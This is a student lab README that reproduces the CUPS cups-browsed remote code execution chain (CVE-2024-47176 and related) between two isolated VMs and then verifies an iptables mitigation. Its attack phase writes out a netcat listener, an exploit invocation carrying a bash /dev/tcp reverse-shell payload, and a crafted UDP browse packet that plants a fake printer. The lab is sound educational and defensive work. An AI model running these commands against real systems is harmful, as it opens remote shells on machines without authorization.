# CUPS cups-browsed RCE (CVE-2024-47176) — Reproduction & Defense Lab

**CSIS4450 Final Project — Track A** · Author: Jorge Monzon (300420723) · December 2026

> **Educational use only.** All steps run inside an isolated VirtualBox
> host-only lab.

## What this repository contains

Everything needed to reproduce the CUPS vulnerability chain (CVE-2024-47176,
CVE-2024-47076, CVE-2024-47175, CVE-2024-47177) in a two-VM lab, exactly as
documented in the project report:

```
cups-rce-lab/
─ README.md                     <- this file (step-by-step reproduction)
─ setup/
  ─ 01-victim-basics.sh       <- victim preparation (updates + tools)
  ─ 02-install-vulnerable-cups.sh  <- downgrades the 4 CUPS packages
                                        to the vulnerable versions
─ exploit/
   ─ CVE-2024-47176.py         <- public PoC (l0n3m4n) WITH the 6 fixes
                                applied (see report, Section 4.3)
   ─ ATTRIBUTION.md            <- original authors and sources
─ defense/
   ─ iptables-block-udp631.sh  <- verified defense (blocks UDP 631+5353)
─ logs/                         <- raw outputs and evidence
─ screenshots/                  <- step-by-step evidence (Figures 1-13)
```

## Lab requirements

- VirtualBox 7.x on a host with ~40 GB free disk and 16 GB RAM (8 GB works
  with smaller VMs)
- Two VMs (see topology below):
  - **Kali-Attacker** — Kali Linux, 4 GB RAM, 2 CPUs
  - **Ubuntu-Victim** — Ubuntu 24.04, 4 GB RAM, 2 CPUs
- Both VMs with **two adapters**: Adapter 1 = NAT (internet, for setup only),
  Adapter 2 = Host-only (`192.168.56.0/24` — the lab network)

```
Kali-Attacker  192.168.56.105  ──host-only──  192.168.56.104  Ubuntu-Victim
```

## Step-by-step reproduction

### Phase 1 — Build the vulnerable victim (internet ON)

On **Ubuntu-Victim**, with the NAT adapter enabled:

```bash
# 1. Basic preparation (updates + tools)
bash setup/01-victim-basics.sh

# 2. Downgrade the four CUPS packages to the vulnerable versions
#    (downloads them from snapshot.ubuntu.com, frozen at 2024-09-01)
bash setup/02-install-vulnerable-cups.sh
```

Verification (expected output):

```bash
apt policy cups-browsed | head -3   # Installed: 2.0.0-0ubuntu10
apt-mark showhold                   # the four packages listed
ss -lun | grep 631                  # 0.0.0.0:631 listening
```

### Phase 2 — Isolate the victim

1. VirtualBox window of the victim: **Devices → Network → Network Settings →
   uncheck "Enable Network Adapter" (Adapter 1)** → OK.
2. Verify isolation: `ping -c 2 8.8.8.8` → `Network is unreachable`.
3. Take a VirtualBox snapshot (e.g. `vulnerable-ready`).

### Phase 3 — Prepare the attacker (Kali, internet ON)

```bash
git clone <this-repository-url>
cd cups-rce-lab/exploit
python3 -m venv venv
source venv/bin/activate
pip install zeroconf ippserver colorama
```

### Phase 4 — THE ATTACK (victim isolated, no internet)

Three terminals on **Kali**:

```bash
# Terminal A - listener (receives the reverse shell)
nc -lvnp 4444

# Terminal B - the exploit (fake printer + poisoned PPD server)
cd cups-rce-lab/exploit
sudo venv/bin/python CVE-2024-47176.py -l 192.168.56.105 -t 192.168.56.104 \
  -s "HP OfficeJet Pro" -r "bash -i >& /dev/tcp/192.168.56.105/4444 0>&1"

# Terminal C - the legacy browse packet (touches the victim's UDP 631)
printf '\x00\x03http://192.168.56.105:631/printers/HP_OfficeJet_Pro "Office" "HP"\n' \
  | sudo nc -u -p 631 -w1 192.168.56.104 631
```

Wait ~60 seconds. Expected: `Target connected, sending payload ...` in
Terminal B. On the **victim**:

```bash
lpstat -v    # the fake printer "HP_OfficeJet_Pro" appears
```

Then trigger a print job on the victim:

```bash
echo "test" | lp -d HP_OfficeJet_Pro
```

Evidence of compromise: the PPD generated on the victim
(`/etc/cups/ppd/HP_OfficeJet_Pro.ppd`) contains attacker-controlled lines
(`*FoomaticRIPCommandLine`, `*MediaType : HAX`).

> Note: full command execution (CVE-2024-47177) is partially blocked by the
> PPD generator escaping in this Ubuntu build — see the report, Sections 4.4
> and 5, for the analysis and evidence.

### Phase 5 — THE DEFENSE (verified mitigation)

On the **victim**:

```bash
sudo iptables -A INPUT -p udp -m multiport --dports 631,5353 -j DROP
sudo systemctl restart cups-browsed      # clears the daemon's memory
sudo lpadmin -x HP_OfficeJet_Pro         # removes the fake printer
```

Repeat Phase 4 → the attack now FAILS: no `Target connected`, and
`lpstat -v` stays empty. To confirm causality, remove the rule
(`sudo iptables -D INPUT 1`) and restart cups-browsed → the attack succeeds
again.

The recommended root-cause fix (official patch) is documented in the report,
Section 4.5.

## Attribution

- Vulnerability discovered by **Simone Margaritelli (@evilsocket)** — see
  `exploit/ATTRIBUTION.md`
- Public PoC used as base: **l0n3m4n/CVE-2024-47176** (six bugs were fixed
  during reproduction — see report, Section 4.3)
- Vendor advisories: OpenPrinting GHSA-rj88-6mr5-rcw8, GHSA-w63j-6g73-wmg5,
  GHSA-7xfx-47qg-grp6, GHSA-p9rh-jxmq-gq47

## References

- NVD: https://nvd.nist.gov/vuln/detail/CVE-2024-47176
- Discoverer's write-up: https://www.evilsocket.net/2024/09/26/Attacking-UNIX-systems-via-CUPS-Part-I/
- Tenable FAQ: https://www.tenable.com/blog/cve-2024-47076-cve-2024-47175-cve-2024-47176-cve-2024-47177-faq-cups-vulnerabilities
- Ubuntu snapshot archive: https://snapshot.ubuntu.com/
